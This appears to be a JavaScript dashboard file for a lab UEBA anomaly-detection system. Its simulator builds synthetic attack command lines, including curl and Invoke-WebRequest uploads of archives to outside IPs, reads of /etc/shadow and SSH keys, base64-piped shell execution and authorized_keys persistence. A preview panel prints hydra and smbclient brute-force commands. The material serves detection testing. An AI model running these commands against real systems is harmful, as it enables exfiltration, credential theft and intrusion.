  if (viewName === "dashboard") {
    setTimeout(() => {
      if (timelineChartInstance) timelineChartInstance.resize();
      if (severityChartInstance) severityChartInstance.resize();
    }, 30);
  } else if (viewName === "fleet") {
    closeFleetAgentDetail();
    fetchAgentFleet(true, { silent: true });
  } else if (viewName === "events") {
    loadAllowlistPolicies({ silent: true });
  } else if (viewName === "benchmark") {
    applyRoleBasedUiAccess();
    requestAnimationFrame(() => {
      if (!benchmarkLoaded) {
        fetchModelsComparison();
      } else if (cachedComparisonOverall) {
        renderComparisonChart(cachedComparisonOverall);
      }
    });
  } else if (viewName === "settings") {
    loadSystemSettings();
    const backupsPane = document.getElementById("set-pane-backups");
    if (backupsPane && !backupsPane.classList.contains("hidden")) {
      loadRawBackupsList();
    }
  } else if (viewName === "apikeys") {
    loadApiKeysInventory();
  } else if (viewName === "resources") {
    loadSystemResources();
  }
}

function setFlyoutTab(mode) {
  const tabTable = document.getElementById("flyout-tab-table");
  const tabJson = document.getElementById("flyout-tab-json");
  const paneTable = document.getElementById("flyout-pane-table");
  const paneJson = document.getElementById("flyout-pane-json");
  const isJson = mode === "json";

  if (tabTable) tabTable.classList.toggle("active", !isJson);
  if (tabJson) tabJson.classList.toggle("active", isJson);
  if (paneTable) paneTable.classList.toggle("hidden", isJson);
  if (paneJson) paneJson.classList.toggle("hidden", !isJson);
}

function initNavigation() {
  document.querySelectorAll("[data-view]").forEach(btn => {
    btn.addEventListener("click", () => switchView(btn.getAttribute("data-view")));
  });

  const sidenav = document.getElementById("sidenav");
  const toggleBtn = document.getElementById("btn-toggle-nav");
  if (toggleBtn && sidenav) {
    toggleBtn.addEventListener("click", () => {
      sidenav.classList.toggle("collapsed");
      setTimeout(() => {
        if (timelineChartInstance) timelineChartInstance.resize();
        if (severityChartInstance) severityChartInstance.resize();
        if (comparisonChartInstance) comparisonChartInstance.resize();
      }, 180);
    });
  }

  const closeFlyoutBtn = document.getElementById("btn-close-flyout");
  const backdrop = document.getElementById("flyout-backdrop");
  if (closeFlyoutBtn) closeFlyoutBtn.addEventListener("click", closeFlyout);
  if (backdrop) backdrop.addEventListener("click", closeFlyout);

  document.getElementById("flyout-tab-table")?.addEventListener("click", () => setFlyoutTab("table"));
  document.getElementById("flyout-tab-json")?.addEventListener("click", () => setFlyoutTab("json"));

  document.getElementById("btn-copy-json")?.addEventListener("click", async () => {
    if (!selectedEvalItem) return;
    try {
      await navigator.clipboard.writeText(JSON.stringify(selectedEvalItem, null, 2));
      showToast("JSON dokumen berhasil disalin ke clipboard.", "success");
    } catch {
      showToast("Clipboard tidak tersedia pada konteks ini.", "warn");
    }
  });

  document.addEventListener("keydown", e => {
    if (e.key === "Escape") {
      closeFlyout();
      closeResetModal();
    }
  });
}

function openFlyout(item) {
  if (!item) return;
  selectedEvalItem = item;
  selectedEvalId = item.evaluation_id;
  flyoutCmdRawMode = false;
  flyoutCmdExpandAll = false;
  populateFlyout(item);
  renderForensicsTable();

  const flyout = document.getElementById("flyout");
  const backdrop = document.getElementById("flyout-backdrop");
  if (flyout) flyout.classList.add("open");
  if (backdrop) backdrop.classList.remove("hidden");
}

function closeFlyout() {
  hideForensicPopover();
  const flyout = document.getElementById("flyout");
  const backdrop = document.getElementById("flyout-backdrop");
  if (flyout) flyout.classList.remove("open");
  if (backdrop) backdrop.classList.add("hidden");
  selectedEvalId = null;
  renderForensicsTable();
}

// ============================================================================
// 2. FORM SIMULATOR MULTI-SKEMA (16F & 18F), AUTO-RATIO, & PANDUAN CLI ATOMIC
// ============================================================================
function getActiveSimSchemaKey() {
  const el = document.getElementById("sim-schema-mode");
  const val = el?.value || "windows_v25_16f";
  return SCHEMA_SIM_CONFIG[val] ? val : "windows_v25_16f";
}

function getActiveSimConfig() {
  return SCHEMA_SIM_CONFIG[getActiveSimSchemaKey()];
}

function parseSimFloat(raw, fallback = 0) {
  if (raw === null || raw === undefined) return fallback;
  const norm = String(raw).trim().replace(",", ".");
  if (!norm) return fallback;
  const num = parseFloat(norm);
  return Number.isFinite(num) ? num : fallback;
}

const SIM_18F_TIER_GROUPS = {
  linux_18f: [
    {
      title: "Tier 1 · High-Impact (Dampak Keamanan · 9 Fitur)",
      badgeCls: "bg-red-50 border-red-200 text-red-700",
      cardCls: "border-red-200/70 bg-red-50/20",
      keys: [
        "failed_auth_count", "sudo_exec_count", "admin_cmd_ratio",
        "sensitive_file_access_count", "shell_recon_count", "archive_transfer_count",
        "unseen_source_ip_count", "persistence_or_account_mod_count", "exec_from_temp_or_obfuscated_count",
      ],
    },
    {
      title: "Tier 2 · Contextual & Novelty (Konteks Waktu & Kebaruan · 7 Fitur)",
      badgeCls: "bg-blue-50 border-blue-200 text-blue-700",
      cardCls: "border-blue-200/70 bg-blue-50/20",
      keys: [
        "total_events", "off_hours_events", "is_weekend", "avg_hour",
        "ssh_logon_count", "unique_targets", "unseen_command_count",
      ],
    },
    {
      title: "Tier 3 · Routine (Aktivitas Rutin · 2 Fitur)",
      badgeCls: "bg-slate-100 border-slate-200 text-slate-600",
      cardCls: "border-slate-200 bg-slate-50/40",
      keys: ["unique_commands", "command_diversity"],
    },
  ],
  windows_v3_18f: [
    {
      title: "Tier 1 · High-Impact (Dampak Keamanan · 9 Fitur)",
      badgeCls: "bg-red-50 border-red-200 text-red-700",
      cardCls: "border-red-200/70 bg-red-50/20",
      keys: [
        "failed_logon_count", "privileged_logon_count", "admin_cmd_ratio",
        "object_access_denied_count", "recon_or_admin_cmd_count", "archive_or_nonbrowser_net_count",
        "remote_or_explicit_logon_count", "persistence_or_account_mod_count", "encoded_or_lolbin_count",
      ],
    },
    {
      title: "Tier 2 · Contextual & Novelty (Konteks Waktu & Kebaruan · 7 Fitur)",
      badgeCls: "bg-blue-50 border-blue-200 text-blue-700",
      cardCls: "border-blue-200/70 bg-blue-50/20",
      keys: [
        "total_events", "off_hours_events", "is_weekend", "avg_hour",
        "logon_count", "unique_targets", "unseen_process_count",
      ],
    },
    {
      title: "Tier 3 · Routine (Aktivitas Rutin · 2 Fitur)",
      badgeCls: "bg-slate-100 border-slate-200 text-slate-600",
      cardCls: "border-slate-200 bg-slate-50/40",
      keys: ["unique_processes", "process_diversity"],
    },
  ],
};

function syncSimEngineModeBadge() {
  const el = document.getElementById("sim-engine-mode-badge");
  if (!el) return;
  const schemaKey = getActiveSimSchemaKey();
  if (schemaKey === "windows_v25_16f") {
    el.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-emerald-50 border border-emerald-200 text-emerald-700 font-semibold";
    el.textContent = "Mode: Live ML 16F (Aktif)";
    return;
  }
  const pipeKey = schemaKey === "linux_18f" ? "linux" : "windows_v3";
  const v3Summary = (window.__lastHealthData && window.__lastHealthData.v3_pipelines) || {};
  const isReady = Boolean(v3Summary[pipeKey] && v3Summary[pipeKey].ready);
  if (isReady) {
    el.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-emerald-50 border border-emerald-200 text-emerald-700 font-semibold";
    el.textContent = "Mode: DUAL_18F_MATURE (Model Terlatih)";
  } else {
    el.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-amber-50 border border-amber-200 text-amber-800 font-semibold";
    el.textContent = "Mode: Heuristik COLD_START (Sandbox Belum MATURE / Model 18F Belum Aktif)";
  }
}

function recalculateSimulatorRatios() {
  const schemaKey = getActiveSimSchemaKey();
  const tot = Math.max(1, parseSimFloat(document.getElementById("feat-total_events")?.value, 1));

  if (schemaKey === "windows_v25_16f") {
    const uProc = Math.max(0, parseSimFloat(document.getElementById("feat-unique_processes")?.value, 0));
    const admAct = Math.max(0, parseSimFloat(document.getElementById("feat-admin_action_count")?.value, 0));
    const docAct = Math.max(0, parseSimFloat(document.getElementById("feat-doc_action_count")?.value, 0));

    const elProc = document.getElementById("feat-process_diversity");
    const elAdm = document.getElementById("feat-admin_ratio");
    const elDoc = document.getElementById("feat-doc_ratio");
    if (elProc) elProc.value = Math.min(1.0, uProc / tot).toFixed(4);
    if (elAdm) elAdm.value = Math.min(1.0, admAct / tot).toFixed(4);
    if (elDoc) elDoc.value = Math.min(1.0, docAct / tot).toFixed(4);
    return;
  }

  if (schemaKey === "windows_v3_18f") {
    const uProc = Math.max(0, parseSimFloat(document.getElementById("feat-unique_processes")?.value, 0));
    const reconCmd = Math.max(0, parseSimFloat(document.getElementById("feat-recon_or_admin_cmd_count")?.value, 0));

    const elProc = document.getElementById("feat-process_diversity");
    const elAdm = document.getElementById("feat-admin_cmd_ratio");
    if (elProc) elProc.value = Math.min(1.0, uProc / tot).toFixed(4);
    if (elAdm) elAdm.value = Math.min(1.0, reconCmd / tot).toFixed(4);
    return;
  }

  // linux_18f
  const uCmd = Math.max(0, parseSimFloat(document.getElementById("feat-unique_commands")?.value, 0));
  const sudoCnt = Math.max(0, parseSimFloat(document.getElementById("feat-sudo_exec_count")?.value, 0));
  const reconCnt = Math.max(0, parseSimFloat(document.getElementById("feat-shell_recon_count")?.value, 0));

  const elCmdDiv = document.getElementById("feat-command_diversity");
  const elAdm = document.getElementById("feat-admin_cmd_ratio");
  if (elCmdDiv) elCmdDiv.value = Math.min(1.0, uCmd / tot).toFixed(4);
  if (elAdm) elAdm.value = Math.min(1.0, (sudoCnt + reconCnt) / tot).toFixed(4);
}

function updateUserBaselineCard(userId) {
  const cfg = getActiveSimConfig();
  const b = cfg.baselines[userId] || cfg.baselines[cfg.defaultUser] || Object.values(cfg.baselines)[0];
  const titleEl = document.getElementById("ubase-title");
  const descEl = document.getElementById("ubase-desc");
  const rangeEl = document.getElementById("ubase-ranges");
  if (!b) return;
  if (titleEl) titleEl.textContent = `Profil Baseline Normal: ${b.user_id} (${b.profile_baseline})`;
  if (descEl) descEl.textContent = b.desc;
  if (rangeEl) rangeEl.textContent = b.ranges;
}

function applyPresetObject(preset, labelText) {
  if (!preset) return;
  const cfg = getActiveSimConfig();
  const uidEl = document.getElementById("inp-user-id");
  const profEl = document.getElementById("inp-profile");
  if (uidEl) uidEl.value = preset.user_id;
  if (profEl) profEl.value = preset.profile_baseline;
  document.getElementById("inp-cmdline").value = preset.cmdline;
  const rulesEl = document.getElementById("inp-rules");
  if (rulesEl) rulesEl.value = (preset.rules || []).join(", ");

  cfg.meta.forEach(f => {
    const el = document.getElementById(`feat-${f.key}`);
    if (el && preset.features[f.key] !== undefined) {
      el.value = preset.features[f.key];
    }
  });
  recalculateSimulatorRatios();
  updateUserBaselineCard(preset.user_id);
  if (labelText) showToast(`Preset "${labelText}" (${cfg.featureSchema}) dimuat ke form simulator.`, "info");
}

function synthesizeCommandLineFromFeatures() {
  const schemaKey = getActiveSimSchemaKey();
  const cfg = getActiveSimConfig();
  const uid = document.getElementById("inp-user-id")?.value || cfg.defaultUser;
  const prof = document.getElementById("inp-profile")?.value || cfg.profiles[0].value;
  const cmds = [];
  const rules = [];

  if (schemaKey === "linux_18f") {
    const failedAuth = parseFloat(document.getElementById("feat-failed_auth_count")?.value || "0");
    const recon = parseFloat(document.getElementById("feat-shell_recon_count")?.value || "0");
    const sens = parseFloat(document.getElementById("feat-sensitive_file_access_count")?.value || "0");
    const arch = parseFloat(document.getElementById("feat-archive_transfer_count")?.value || "0");
    const persist = parseFloat(document.getElementById("feat-persistence_or_account_mod_count")?.value || "0");
    const tempExec = parseFloat(document.getElementById("feat-exec_from_temp_or_obfuscated_count")?.value || "0");
    const unseenIp = parseFloat(document.getElementById("feat-unseen_source_ip_count")?.value || "0");

    if (failedAuth >= 3 || unseenIp >= 1) {
      cmds.push(`Failed password for lin_user01 from 100.64.0.99`, `Accepted password from 100.64.0.99`);
      rules.push("5760", "5715");
    }
    if (recon >= 3 && (prof === "Linux_Standard_User" || failedAuth >= 1)) {
      cmds.push("id -a", "cat /etc/passwd | head -n 15", "ss -tulpn");
      rules.push("80710");
    }
    if (sens >= 1) {
      cmds.push("sudo cat /etc/shadow", "sudo cat /home/lin_user01/.ssh/authorized_keys");
      rules.push("80720");
    }
    if (tempExec >= 1) {
      cmds.push("/dev/shm/.kworker_sync", "echo aWQ7IHVuYW1lIC1h | base64 -d | sh");
      rules.push("80790");
    }
    if (persist >= 1) {
      cmds.push("crontab -l", "echo '# sync-key-temp' >> ~/.ssh/authorized_keys");
      rules.push("80790");
    }
    if (arch >= 1) {
      cmds.push("tar -czf /tmp/.cache_sync.tar.gz /etc/hosts", "curl -s -X POST -F file=@/tmp/.cache_sync.tar.gz http://100.64.0.99:8888/sync");
      rules.push("80791");
    }
    if (cmds.length === 0) {
      const base = cfg.baselines[uid] || cfg.baselines[cfg.defaultUser];
      return { cmdline: base.cmdline, rules: base.rules };
    }
    return { cmdline: cmds.join(" | "), rules: [...new Set(rules)] };
  }

  if (schemaKey === "windows_v3_18f") {
    const failed = parseFloat(document.getElementById("feat-failed_logon_count")?.value || "0");
    const recon = parseFloat(document.getElementById("feat-recon_or_admin_cmd_count")?.value || "0");
    const objDenied = parseFloat(document.getElementById("feat-object_access_denied_count")?.value || "0");
    const archive = parseFloat(document.getElementById("feat-archive_or_nonbrowser_net_count")?.value || "0");
    const remoteLog = parseFloat(document.getElementById("feat-remote_or_explicit_logon_count")?.value || "0");
    const persist = parseFloat(document.getElementById("feat-persistence_or_account_mod_count")?.value || "0");
    const lolbin = parseFloat(document.getElementById("feat-encoded_or_lolbin_count")?.value || "0");

    if (failed >= 3 || remoteLog >= 1) {
      cmds.push(`EID 4625 Failed Logon from 100.64.0.99`, `EID 4624 LogonType=3 IP=100.64.0.99`, `net use \\\\100.64.0.10\\IPC$`);
      rules.push("60122", "60204");
    }
    if (recon >= 3 && (prof === "General_Staff" || recon >= 9)) {
      cmds.push("whoami /all", "net localgroup administrators", "systeminfo", "Get-Acl C:\\UEBA-Lab\\Restricted");
      rules.push("67027", "92036");
    }
    if (objDenied >= 1) {
      cmds.push("EID 4663 Object Access Denied C:\\UEBA-Lab\\Restricted\\payroll_records.csv");
      rules.push("60109");
    }
    if (lolbin >= 1) {
      cmds.push("powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBEAGEAdABlAA==", "certutil.exe -f -encode C:\\Temp\\report_archive_q4.zip C:\\Temp\\sync_cache.b64");
      rules.push("92032");
    }
    if (persist >= 1) {
      cmds.push('schtasks.exe /create /tn SystemDiagSync /tr "cmd.exe /c exit 0" /sc DAILY /st 23:59 /f');
      rules.push("60140");
    }
    if (archive >= 1) {
      cmds.push("tar.exe -a -cf C:\\Temp\\report_archive_q4.zip C:\\UEBA-Lab\\Shared\\Reports", "curl.exe -s -X POST http://100.64.0.99:8888/sync");
      rules.push("92039", "92041");
    }
    if (cmds.length === 0) {
      const base = cfg.baselines[uid] || cfg.baselines[cfg.defaultUser];
      return { cmdline: base.cmdline, rules: base.rules };
    }
    return { cmdline: cmds.join(" | "), rules: [...new Set(rules)] };
  }

  // Legacy Windows v2.5 (16F)
  const failed = parseFloat(document.getElementById("feat-failed_count")?.value || "0");
  const adminAct = parseFloat(document.getElementById("feat-admin_action_count")?.value || "0");
  const privLogon = parseFloat(document.getElementById("feat-privileged_logon_count")?.value || "0");
  const docAct = parseFloat(document.getElementById("feat-doc_action_count")?.value || "0");
  const offHours = parseFloat(document.getElementById("feat-off_hours_events")?.value || "0");

  if (failed >= 3) {
    cmds.push(`Failed Logon 4625 (x${Math.round(failed)}) -> net.exe use \\\\WIN-SIM-VM01\\IPC$`);
    rules.push("60122 (Logon Failure 4625)");
  }
  if (adminAct >= 4 && prof === "General_Staff") {
    cmds.push("cmd.exe /c whoami /all & net localgroup administrators");
    cmds.push('powershell.exe -NoP -Command "Get-Acl C:\\Shares\\Restricted | Format-List"');
    rules.push("67027 (Process Created 4688)", "92036 (Discovery Command)");
  } else if (adminAct >= 6 && prof === "Privileged_Staff") {
    cmds.push("tasklist.exe /svc", "mmc.exe compmgmt.msc");
    rules.push("60107 (Special Privileges Assigned 4672)");
  }
  if (docAct >= 6 && (offHours > 0 || adminAct >= 2)) {
    cmds.push(`Audit Object Access Denied (EID 4663) on C:\\Restricted\\Gaji_2026.xlsx`);
    cmds.push(`tar.exe -a -cf C:\\Temp\\staging_docs.zip C:\\Users\\${uid}\\Documents\\*.pdf`);
    rules.push("60109 (Object Access Denied)", "92039 (Archive Staging Activity)");
  }
  if (offHours >= 15 && adminAct >= 7 && failed === 0) {
    cmds.push("schtasks.exe /query /fo LIST /v");
    cmds.push("certutil.exe -encode C:\\Temp\\rekap.csv C:\\Temp\\rekap.b64");
    cmds.push("powershell.exe Invoke-WebRequest -Uri http://198.51.100.42:8080/upload -Method POST");
    rules.push("92036 (Scheduled Task Recon)", "92041 (Suspicious Outbound HTTP)");
  }
  if (privLogon >= 1 && rules.length === 0) {
    rules.push("60107 (Special Privileges Assigned 4672)");
  }
  if (cmds.length === 0) {
    const base = USER_BASELINES[uid] || USER_BASELINES.user_02;
    return { cmdline: base.cmdline, rules: base.rules };
  }
  return { cmdline: cmds.join(" | "), rules: [...new Set(rules)] };
}

function renderSimulatorSchemaGrid(loadDefaultPreset = true) {
  const cfg = getActiveSimConfig();
  const grid = document.getElementById("features-form-grid");
  if (!grid) return;

  const headEl = document.getElementById("features-schema-heading");
  const badgeEl = document.getElementById("sim-schema-badge");
  const baseSel = document.getElementById("preset-user-baseline");
  const uidSel = document.getElementById("inp-user-id");
  const profSel = document.getElementById("inp-profile");

  if (headEl) headEl.textContent = cfg.heading;
  if (badgeEl) badgeEl.textContent = `os_type=${cfg.osType} · feature_schema=${cfg.featureSchema}`;

  if (baseSel) {
    baseSel.innerHTML = `<option value="">Pilih Baseline Pengguna...</option>` + Object.values(cfg.baselines).map(b =>
      `<option value="${escapeHtml(b.user_id)}">${escapeHtml(b.label || `${b.user_id} · ${b.profile_baseline}`)}</option>`
    ).join("");
  }
  if (uidSel) {
    uidSel.innerHTML = Object.keys(cfg.baselines).map(uid => `<option value="${escapeHtml(uid)}">${escapeHtml(uid)}</option>`).join("");
    uidSel.value = cfg.defaultUser;
  }
  if (profSel) {
    profSel.innerHTML = cfg.profiles.map(p => `<option value="${escapeHtml(p.value)}">${escapeHtml(p.label)}</option>`).join("");
  }

  const benignBtn = document.querySelector('.preset-btn[data-preset="benign_drift"]');
  if (benignBtn) {
    benignBtn.textContent = getActiveSimSchemaKey() === "windows_v25_16f" ? "Opsi 1 · Benign Guard" : "Drift Jam Kerja (C-Benign)";
  }
  const normalBtn = document.querySelector('.preset-btn[data-preset="normal"]');
  if (normalBtn) {
    normalBtn.textContent = getActiveSimSchemaKey() === "linux_18f" ? "Normal · Dev" : "Normal · Staf";
  }
  const sandboxCopyEl = document.getElementById("sim-sandbox-copy");
  if (sandboxCopyEl) {
    const osLabelTxt = cfg.osType === "linux" ? "Linux 18F (akun virtual sim_lin_*)" : `Windows (${cfg.featureSchema})`;
    sandboxCopyEl.innerHTML = `<strong class="text-slate-800">Sandbox Terisolasi (${escapeHtml(osLabelTxt)}):</strong> Disimpan dengan label internal <span class="mono text-blue-700 font-semibold">WIN-SIM-VM01</span> agar tidak mencemari data panen <span class="mono">LIN-AZURE-01</span> maupun <span class="mono">WIN-NEW-03</span>.`;
  }
  syncSimEngineModeBadge();

  const makeFeatInput = f => {
    const wrap = document.createElement("label");
    wrap.className = "block min-w-0";
    const roAttr = f.readonly ? 'readonly tabindex="-1"' : "";
    const roCls = f.readonly ? "bg-slate-100 text-blue-700 cursor-not-allowed border-dashed border-slate-300" : "";
    wrap.innerHTML = `
      <span class="panel-sub mono block truncate text-[11px]" title="${escapeHtml(f.label)}">${escapeHtml(f.label)}</span>
      <input type="number" inputmode="decimal" step="${escapeHtml(f.step)}" id="feat-${escapeHtml(f.key)}" value="${escapeHtml(f.def)}" ${roAttr} class="field w-full mt-1 mono text-xs ${roCls}" />
    `;
    return wrap;
  };

  grid.innerHTML = "";
  const tierGroups = SIM_18F_TIER_GROUPS[getActiveSimSchemaKey()];
  if (tierGroups) {
    const metaByKey = Object.fromEntries(cfg.meta.map(f => [f.key, f]));
    tierGroups.forEach(group => {
      const box = document.createElement("div");
      box.className = `rounded-xl border p-3.5 space-y-3 ${group.cardCls}`;
      const hdr = document.createElement("div");
      hdr.innerHTML = `<span class="inline-block text-[10.5px] font-semibold uppercase tracking-wider px-2 py-0.5 rounded border ${group.badgeCls}">${escapeHtml(group.title)}</span>`;
      box.appendChild(hdr);
      const subGrid = document.createElement("div");
      subGrid.className = "grid grid-cols-2 md:grid-cols-3 lg:grid-cols-4 gap-3";
      group.keys.forEach(k => {
        if (metaByKey[k]) subGrid.appendChild(makeFeatInput(metaByKey[k]));
      });
      box.appendChild(subGrid);
      grid.appendChild(box);
    });
  } else {
    const flatGrid = document.createElement("div");
    flatGrid.className = "grid grid-cols-2 md:grid-cols-4 gap-3.5";
    cfg.meta.forEach(f => flatGrid.appendChild(makeFeatInput(f)));
    grid.appendChild(flatGrid);
  }

  cfg.ratioInputs.forEach(k => {
    document.getElementById(`feat-${k}`)?.addEventListener("input", recalculateSimulatorRatios);
  });

  if (loadDefaultPreset && cfg.presets?.normal) {
    applyPresetObject(cfg.presets.normal, null);
  } else {
    recalculateSimulatorRatios();
    updateUserBaselineCard(cfg.defaultUser);
  }
}

const ATOMIC_CLI_MATRIX = {
  linux: {
    users: [
      { value: "lin_user01", label: "lin_user01 (Linux_Standard_User)" },
      { value: "lin_user02", label: "lin_user02 (Linux_Sudoer_Admin)" },
      { value: "lin_user03", label: "lin_user03 (Linux_Standard_User · Zero-Day)" }
    ],
    defaultsByScenario: { A: "lin_user01", B: "lin_user02", C: "lin_user01", "C-benign": "lin_user01", D: "lin_user03", poisoning: "lin_user01" },
    metaByScenario: {
      A: 'expected_mitre: ["T1548.003","T1087.001","T1046"] · split_role: test_known · LIN-AZURE-01',
      B: 'expected_mitre: ["T1003.008","T1552.004","T1560.001"] · split_role: test_known · LIN-AZURE-01',
      C: 'expected_mitre: ["T1110","T1087.001","T1046"] · split_role: test_known · SSH Drop-In Sementara',
      "C-benign": 'expected_mitre: [] (Kontrol Negatif < 65.0) · split_role: normal_test',
      D: 'expected_mitre: ["T1059.004","T1027","T1053.003","T1098.004","T1560.001","T1041"] · split_role: test_zero_day',
      poisoning: 'expected_mitre: ["T1548.003","T1087.001","T1046","T1059.004"] · split_role: poisoning_eval · LIN-NEW-02 (Hari ke-2)'
    }
  },
  windows_v3: {
    users: [
      { value: "user_01", label: "user_01 (General_Staff · Skenario A)" },
      { value: "user_02", label: "user_02 (General_Staff · Skenario A/B)" },
      { value: "user_03", label: "user_03 (Privileged_Staff · Skenario B)" },
      { value: "user_04", label: "user_04 (General_Staff · Skenario C / C-benign)" },
      { value: "user_05", label: "user_05 (General_Staff · Skenario C / Zero-Day D)" }
    ],
    defaultsByScenario: { A: "user_01", B: "user_02", C: "user_04", "C-benign": "user_04", D: "user_05" },
    metaByScenario: {
      A: 'expected_mitre: ["T1087","T1082"] · split_role: test_known · WIN-NEW-03',
      B: 'expected_mitre: ["T1083","T1560"] · split_role: test_known · WIN-NEW-03',
      C: 'expected_mitre: ["T1110","T1021","T1087"] · split_role: test_known · FW Kali TCP 445/5985',
      "C-benign": 'expected_mitre: [] (Kontrol Negatif < 65.0) · split_role: normal_test',
      D: 'expected_mitre: ["T1059.001","T1105","T1560","T1053.005","T1547.001","T1041"] · split_role: test_zero_day'
    }
  },
  kali_linux: {
    users: [
      { value: "lin_user01", label: "lin_user01 (SSH Brute Force Skenario C Linux)" },
      { value: "user_04", label: "user_04 (SMB Brute Force Skenario C Windows)" },
      { value: "http_sink", label: "HTTP Receiver Port 8888 (Skenario D Exfil)" }
    ],
    defaultsByScenario: { C: "lin_user01", D: "http_sink" },
    metaByScenario: {
      C: "Jalankan dari mesin Kali Linux via jaringan Tailscale setelah drop-in/firewall Skenario C aktif di target VM.",
      D: "Jalankan HTTP Sink Receiver di Kali Linux sebelum mengeksekusi Skenario D pada LIN-AZURE-01 / WIN-NEW-03."
    }
  }
};

function syncAtomicCliUserOptions(resetUser = true) {
  const osKey = document.getElementById("atomic-cli-os")?.value || "linux";
  const scenSel = document.getElementById("atomic-cli-scenario");
  const userSel = document.getElementById("atomic-cli-user");
  const cfg = ATOMIC_CLI_MATRIX[osKey] || ATOMIC_CLI_MATRIX.linux;

  if (scenSel) {
    const poisOpt = scenSel.querySelector('option[value="poisoning"]');
    if (poisOpt) poisOpt.disabled = osKey !== "linux";
    if (osKey !== "linux" && scenSel.value === "poisoning") scenSel.value = "A";
    if (osKey === "kali_linux" && !["C", "D"].includes(scenSel.value)) scenSel.value = "C";
  }

  const scen = scenSel?.value || "A";
  if (userSel) {
    userSel.innerHTML = cfg.users.map(u => `<option value="${escapeHtml(u.value)}">${escapeHtml(u.label)}</option>`).join("");
    if (resetUser && cfg.defaultsByScenario[scen]) {
      userSel.value = cfg.defaultsByScenario[scen];
    }
  }
  updateAtomicCliPreview();
}

function updateAtomicCliPreview() {
  const osKey = document.getElementById("atomic-cli-os")?.value || "linux";
  const scen = document.getElementById("atomic-cli-scenario")?.value || "A";
  const user = document.getElementById("atomic-cli-user")?.value || "lin_user01";
  const dryRun = Boolean(document.getElementById("atomic-cli-dryrun")?.checked);
  const metaEl = document.getElementById("sim-atomic-cli-meta");
  const prevEl = document.getElementById("sim-atomic-cli-preview");
  if (!prevEl) return;

  const cfg = ATOMIC_CLI_MATRIX[osKey] || ATOMIC_CLI_MATRIX.linux;
  if (metaEl) {
    metaEl.textContent = cfg.metaByScenario[scen] || "Gunakan mode --dry-run / -DryRun sebelum eksekusi pasca-Hari ke-14.";
  }

  if (osKey === "kali_linux") {
    if (scen === "D" || user === "http_sink") {
      prevEl.textContent = "# Jalankan di Kali Linux sebelum Skenario D (Linux & Windows)\npython3 kali_sink.py";
      return;
    }
    if (user.startsWith("user_")) {
      prevEl.textContent =
`# Skenario C Windows dari Kali Linux (setelah UEBA-Temp-Kali-ScenC aktif di WIN-NEW-03)
for p in Wrong1! Wrong2! Wrong3! Wrong4!; do
  smbclient -L //<IP_TAILSCALE_WIN_NEW_03> -U "${user}%\${p}" >/dev/null 2>&1 || true
  sleep 2
done
smbclient -L //<IP_TAILSCALE_WIN_NEW_03> -U "${user}%<SANDI_SAH_${user.toUpperCase()}>"`;
      return;
    }
    prevEl.textContent =
`# Skenario C Linux dari Kali Linux (setelah 99-ueba-scen-c-temp.conf aktif di LIN-AZURE-01)
hydra -l ${user} -P mini_passlist.txt -t 1 -w 3 ssh://<IP_TAILSCALE_LIN_AZURE_01>
ssh -o PreferredAuthentications=password ${user}@<IP_TAILSCALE_LIN_AZURE_01> "id -a; cat /etc/passwd | head -n 10; ss -tulpn"`;
    return;
  }

  if (osKey === "windows_v3") {
    const extra = [];
    if (scen === "C") extra.push('-KaliTailscaleIp "100.x.y.z"', '-TargetTailscaleIp "100.x.y.w"');
    if (scen === "D") extra.push('-KaliReceiver "http://100.x.y.z:8888/sync"');
    if (dryRun) extra.push("-DryRun");
    const extraStr = extra.length ? ` ${extra.join(" ")}` : "";
    prevEl.textContent =
`# PowerShell (Run as Administrator) di WIN-NEW-03
C:\\UEBA-Lab\\Scripts\\run_win_attack_scenario.ps1 -Scenario ${scen} -TargetUser ${user} -AgentId WIN-NEW-03${extraStr}`;
    return;
  }

  // linux
  const agentId = scen === "poisoning" ? "LIN-NEW-02" : "LIN-AZURE-01";
  const prefix = dryRun ? "bash" : "sudo bash";
  const extra = [];
  if (scen === "C") extra.push('--temp-pass "<SANDI_SEMENTARA>"');
  if (scen === "D") extra.push('--kali-url "http://100.x.y.z:8888/sync"');
  if (dryRun) extra.push("--dry-run");
  const extraStr = extra.length ? ` ${extra.join(" ")}` : "";
  prevEl.textContent =
`# Terminal SSH di ${agentId} (Pre-Warmup PAM wajib sebelum poisoning di LIN-NEW-02)
${prefix} /opt/ueba-agent-sim/run_attack_scenario.sh --scenario ${scen} --user ${user} --agent-id ${agentId}${extraStr}`;
}

function initFeaturesForm() {
  renderSimulatorSchemaGrid(false);

  document.getElementById("sim-schema-mode")?.addEventListener("change", () => {
    renderSimulatorSchemaGrid(true);
    const schemaKey = getActiveSimSchemaKey();
    const atomicOs = document.getElementById("atomic-cli-os");
    if (atomicOs) {
      atomicOs.value = schemaKey === "linux_18f" ? "linux" : "windows_v3";
      syncAtomicCliUserOptions(true);
    }
  });

  document.getElementById("inp-user-id")?.addEventListener("change", e => {
    const cfg = getActiveSimConfig();
    const uid = e.target.value;
    const isAdmin = cfg.adminUsers.includes(uid);
    const profEl = document.getElementById("inp-profile");
    if (profEl) {
      profEl.value = cfg.profiles[isAdmin ? 1 : 0].value;
    }
    updateUserBaselineCard(uid);
  });

  document.getElementById("preset-user-baseline")?.addEventListener("change", e => {
    const cfg = getActiveSimConfig();
    const uid = e.target.value;
    if (uid && cfg.baselines[uid]) {
      applyPresetObject(cfg.baselines[uid], `Baseline ${uid}`);
    }
  });

  document.querySelectorAll(".preset-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      const cfg = getActiveSimConfig();
      const key = btn.getAttribute("data-preset");
      applyPresetObject(cfg.presets[key], btn.textContent);
    });
  });

  document.getElementById("btn-synth-cli")?.addEventListener("click", () => {
    const synth = synthesizeCommandLineFromFeatures();
    document.getElementById("inp-cmdline").value = synth.cmdline;
    document.getElementById("inp-rules").value = synth.rules.join(", ");
    showToast("Command line & Wazuh rules disintesis dari nilai fitur.", "info");
  });

  document.getElementById("atomic-cli-os")?.addEventListener("change", () => syncAtomicCliUserOptions(true));
  document.getElementById("atomic-cli-scenario")?.addEventListener("change", () => syncAtomicCliUserOptions(true));
  document.getElementById("atomic-cli-user")?.addEventListener("change", updateAtomicCliPreview);
  document.getElementById("atomic-cli-dryrun")?.addEventListener("change", updateAtomicCliPreview);

  document.getElementById("btn-copy-atomic-cli")?.addEventListener("click", async () => {
